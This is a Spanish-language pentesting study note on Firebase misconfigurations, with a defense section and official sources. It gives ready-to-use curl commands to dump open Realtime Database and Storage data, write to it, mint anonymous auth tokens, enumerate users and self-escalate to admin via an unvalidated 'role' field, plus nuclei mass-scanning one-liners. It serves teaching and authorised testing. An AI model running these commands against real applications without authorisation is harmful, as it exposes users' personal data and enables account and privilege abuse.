---
tags:
  - Web/Red-Team
  - NoSQLi
  - Pentesting/Explotacion
Descripción: "Cuando el cliente habla directo con la base de datos toda la autorización vive en las Security Rules: cómo encontrarlas, auditarlas y abusar del registro anónimo"
Fecha de actualización: 2026-12-17
Nota previa: "[[11 - CouchDB]]"
Nota siguiente: "[[13 - DynamoDB, Cassandra (CQL) y Neo4j (Cypher)]]"
Area: "[[NoSQL Injection.base|NoSQL Injection]]"
---

Firebase invierte el modelo de los motores anteriores: <mark style="background: #ADCCFFA6;">no hay backend propio — el navegador o la app móvil hablan **directamente** con la base de datos de Google</mark>, y toda la autorización vive en un fichero de reglas declarativas que se evalúan del lado servidor.

No hay inyección de operadores aquí, porque no hay un backend que concatene nada. El bug es otro y es más grave: <mark style="background: #FFB86CA6;">una regla mal escrita expone la base entera a internet, sin explotación</mark>. Es uno de los hallazgos más frecuentes y mejor pagados en bug bounty móvil y de SPA, y aparece con mucha más frecuencia que un `$where` explotable.

# Los dos productos (que no son el mismo)

| | Realtime Database (RTDB) | Cloud Firestore |
| - | - | - |
| Modelo | Un único árbol JSON gigante | Colecciones de documentos |
| Endpoint | `https://<id>.firebaseio.com` o `https://<id>.<región>.firebasedatabase.app` | `https://firestore.googleapis.com/v1/...` |
| Volcado trivial | `GET /.json` | API REST por colección |
| Lenguaje de reglas | Expresiones sobre rutas, con `.read`/`.write` | `rules_version = '2'`, `match`/`allow` |
| Reglas en cascada | <mark style="background: #FF5582A6;">Sí: un `read: true` en un nodo padre concede **todo** lo que cuelga de él</mark> | No: cada `match` es independiente |

Esa última fila es la diferencia que más errores causa. En RTDB, conceder lectura en la raíz para "simplificar durante el desarrollo" abre el árbol completo y nadie lo nota hasta que alguien pide `/.json`.

# Paso 1: encontrar la configuración

La configuración de Firebase es **pública por diseño**: va embebida en el bundle de JavaScript o en el APK.

```shell-session
$ curl -s https://target.com/static/js/main.*.js | grep -oE '(apiKey|projectId|databaseURL|storageBucket|appId)"?\s*:\s*"[^"]+"'
apiKey: "AIzaSyB...-xxxxxxxxxxxxxxxxxxx"
projectId: "mi-app-prod"
databaseURL: "https://mi-app-prod-default-rtdb.firebaseio.com"
storageBucket: "mi-app-prod.appspot.com"
```

En móvil, el mismo dato está en `res/values/strings.xml` o en `google-services.json` dentro del APK. Tres atajos más: buscar `firebaseio.com` y `AIza` en GitHub, en los *source maps* (`.js.map`) y en el historial de `wayback`.

> [!warning]+ La `apiKey` de Firebase NO es un secreto — y reportarla como tal es ruido
> <mark style="background: #8000E1A6;">Google documenta explícitamente que la clave de API de Firebase está pensada para ir en el cliente</mark>: solo identifica el proyecto ante los servicios de Google, no autoriza nada. Reportar "API key expuesta en el bundle" es el falso positivo más común de todo el ecosistema y se cierra como *informational* en cualquier programa serio. <mark style="background: #FF5582A6;">El hallazgo es lo que la clave te permite **hacer**</mark>: leer la base, escribir en ella, registrarte cuando no deberías, o listar un bucket. Demuestra el impacto o no lo reportes. Fuente: [Firebase — Are API keys safe to expose?](https://firebase.google.com/docs/projects/api-keys).

# Paso 2: probar las reglas

## Realtime Database

La prueba es una línea. Añadir `.json` a cualquier ruta del RTDB devuelve ese subárbol:

```shell-session
$ curl -s 'https://mi-app-prod-default-rtdb.firebaseio.com/.json'
{"users":{"-NxAb...":{"email":"victima@x.com","role":"user","phone":"+34..."}},"orders":{...}}

$ curl -s 'https://mi-app-prod-default-rtdb.firebaseio.com/users.json?print=pretty'
$ curl -s 'https://mi-app-prod-default-rtdb.firebaseio.com/.json?shallow=true'   # solo las claves de primer nivel
```

<mark style="background: #FF5582A6;">Si responde con datos en vez de `{"error":"Permission denied"}`, la base está abierta a internet</mark>. El parámetro `shallow=true` es el que hay que usar primero en una base grande: lista las claves del nivel superior sin descargar gigabytes, lo que además es mucho más limpio de cara al informe.

La escritura se prueba con un `PUT` a una ruta nueva e inofensiva:

```shell-session
$ curl -s -X PUT -d '"poc-20261217"' \
    'https://mi-app-prod-default-rtdb.firebaseio.com/pentest_poc.json'
```

Y las reglas, cuando hay suerte, se leen directamente:

```shell-session
$ curl -s 'https://mi-app-prod-default-rtdb.firebaseio.com/.settings/rules.json'
```

## Firestore

Firestore no tiene el atajo `.json`; se habla con su API REST:

```shell-session
$ curl -s "https://firestore.googleapis.com/v1/projects/mi-app-prod/databases/(default)/documents/users?key=AIzaSy..."
```

El nombre de la colección hay que conocerlo o adivinarlo (`users`, `profiles`, `orders`, `messages`, `config`, `admins`) — normalmente sale del propio bundle de JavaScript, que contiene las llamadas `collection("…")` de la aplicación. Una pasada de `grep -oE 'collection\(["'\'']([a-zA-Z_]+)'` sobre el bundle da la lista completa en segundos.

# Paso 3: abusar del registro anónimo

La trampa que convierte "está protegido" en "está abierto". La regla que casi todo el mundo escribe:

```javascript
rules_version = '2';
service cloud.firestore {
  match /databases/{database}/documents {
    match /{document=**} {
      allow read, write: if request.auth != null;   // ← "solo usuarios autenticados"
    }
  }
}
```

<mark style="background: #FFB86CA6;">`request.auth != null` significa "cualquiera con un token", no "cualquiera de mis usuarios legítimos"</mark>. Si el proyecto tiene habilitado el registro por email/contraseña o la autenticación anónima —lo habitual—, el atacante se fabrica su propio token con la `apiKey` pública:

```shell-session
# Registro anónimo: ni email ni contraseña
$ curl -s -X POST \
    "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=AIzaSy..." \
    -H 'Content-Type: application/json' -d '{"returnSecureToken":true}'
{"idToken":"eyJhbGciOi...","refreshToken":"...","localId":"Xk2...","expiresIn":"3600"}

# Y ahora se usa ese idToken como cualquier usuario autenticado
$ curl -s "https://firestore.googleapis.com/v1/projects/mi-app-prod/databases/(default)/documents/users" \
    -H "Authorization: Bearer eyJhbGciOi..."
```

Lo mismo sirve con `accounts:signUp` pasando `email` y `password` si el proveedor de email/contraseña está activo. <mark style="background: #8000E1A6;">En ambos casos el atacante pasa de "no autenticado" a "autenticado" sin aprobación de nadie</mark>, y con eso satisface la regla.

Comprobar qué proveedores están habilitados antes de intentarlo:

```shell-session
$ curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:createAuthUri?key=AIzaSy..." \
    -H 'Content-Type: application/json' \
    -d '{"identifier":"test@example.com","continueUri":"http://localhost"}'
```

La respuesta indica si el identificador está registrado (`registered: true/false`) — lo que, de paso, es [[01 - Enumeración de usuarios|enumeración de usuarios]] contra el proyecto.

# Paso 4: escalada por escritura sin validación

Una regla puede permitir que el usuario escriba su propio documento sin comprobar **qué** escribe:

```javascript
match /users/{userId} {
  allow write: if request.auth.uid == userId;   // correcto en cuanto a "quién"
}                                              // pero no valida "qué"
```

Si la aplicación guarda el rol en ese mismo documento, el usuario se asciende a sí mismo:

```json
PATCH /v1/projects/.../documents/users/<mi-uid>
{ "fields": { "role": { "stringValue": "admin" },
              "credits": { "integerValue": "999999" } } }
```

<mark style="background: #FF5582A6;">Esto es *mass assignment* sobre la base de datos</mark>, sin backend de por medio. La regla correcta tiene que enumerar los campos permitidos:

```javascript
allow update: if request.auth.uid == userId
  && request.resource.data.diff(resource.data).affectedKeys()
       .hasOnly(['displayName', 'avatarUrl']);
```

# El bucket de Storage

`storageBucket` del config apunta a un bucket de Cloud Storage con sus propias reglas, que se auditan igual:

```shell-session
$ curl -s "https://firebasestorage.googleapis.com/v0/b/mi-app-prod.appspot.com/o"
$ curl -s "https://storage.googleapis.com/mi-app-prod.appspot.com"   # listado estilo GCS
```

Suele contener fotos de perfil, documentos subidos y, con alarmante frecuencia, volcados y backups.

# Herramientas

<mark style="background: #FFB8EBA6;">El grueso del trabajo es `curl` y leer reglas</mark>, pero hay instrumental que escala el barrido cuando tienes cientos de dominios:

| Herramienta | Uso real |
| - | - |
| `nuclei -t http/exposures/configs/firebase-*.yaml` | Barrido masivo: detecta RTDB abierta y configs expuestas sobre una lista de hosts |
| [Firepwn](https://github.com/0xbigshaq/firepwn-tool) | Interfaz web que carga tu config de Firebase y te deja lanzar lecturas, escrituras y `signUp` desde el navegador con el SDK oficial — la vía más rápida para probar reglas de Firestore sin escribir código |
| [Baserunner](https://github.com/iosiro/baserunner) | Lo mismo, con mejor soporte de consultas de Firestore y de Storage |
| [`firebase-tools`](https://firebase.google.com/docs/cli) (oficial) | `firebase database:get /` y `firebase firestore:indexes` si consigues credenciales con permisos |
| `apktool` + `grep` | Extraer `google-services.json` de un APK |

El patrón con `nuclei` para una lista de objetivos:

```shell-session
$ nuclei -l hosts.txt -t http/exposures/configs/ -tags firebase -silent
$ echo "mi-app-prod-default-rtdb.firebaseio.com" | httpx -path "/.json" -mc 200 -silent
```

# Defensa

| Medida | Qué cierra |
| - | - |
| Reglas **deny-by-default**: partir de `allow read, write: if false` y abrir por ruta | Base abierta |
| Nunca usar `if request.auth != null` como única condición | El registro anónimo |
| Validar los campos escribibles con `affectedKeys().hasOnly([...])` | Mass assignment / autoascenso |
| Guardar el rol **fuera** del documento que el usuario puede escribir (en *custom claims* del token) | Escalada de privilegios |
| Desactivar los proveedores de autenticación que no se usan | Registro no deseado |
| **Firebase App Check** | Peticiones que no vienen de tu app legítima |
| `firebase deploy --only firestore:rules` en CI + tests del emulador | Reglas que se relajan "temporalmente" y se quedan |

<mark style="background: #8000E1A6;">App Check es la medida que cambia el juego</mark>: ata las peticiones a una app verificada (Play Integrity, DeviceCheck, reCAPTCHA Enterprise), así que un `curl` con la `apiKey` deja de valer aunque las reglas sean laxas. No sustituye a unas reglas correctas, pero convierte el barrido masivo en algo mucho menos productivo.

> [!info]+ El mismo patrón, con GraphQL delante
> Firebase no es el único *backend-as-a-service* que mueve toda la autorización a un fichero de reglas. Hasura genera la API GraphQL desde Postgres y decide los permisos con metadatos; Supabase hace lo propio con RLS y una clave `anon` pública. <mark style="background: #FFB8EBA6;">La regla "basta con estar autenticado" falla igual en los tres</mark>, y los endpoints de administración (`/v1/metadata`, `/v2/query` con `run_sql`, `/v1alpha1/pg_dump`) convierten un admin secret filtrado en compromiso total de la base de datos: [[10 - Hasura y el GraphQL gestionado]].

El último tramo del recorrido cubre tres motores donde la inyección vuelve a parecerse a la SQLi clásica: [[13 - DynamoDB, Cassandra (CQL) y Neo4j (Cypher)]].

> [!info]+ Fuentes
> - [Firebase — Security Rules](https://firebase.google.com/docs/rules) · [¿Son seguras las API keys expuestas?](https://firebase.google.com/docs/projects/api-keys) · [App Check](https://firebase.google.com/docs/app-check)
> - [Firebase Auth REST API (`accounts:signUp`, `accounts:createAuthUri`)](https://firebase.google.com/docs/reference/rest/auth)
> - [Firestore REST API](https://firebase.google.com/docs/firestore/use-rest-api) · [RTDB REST API (`.json`, `shallow`)](https://firebase.google.com/docs/reference/rest/database)
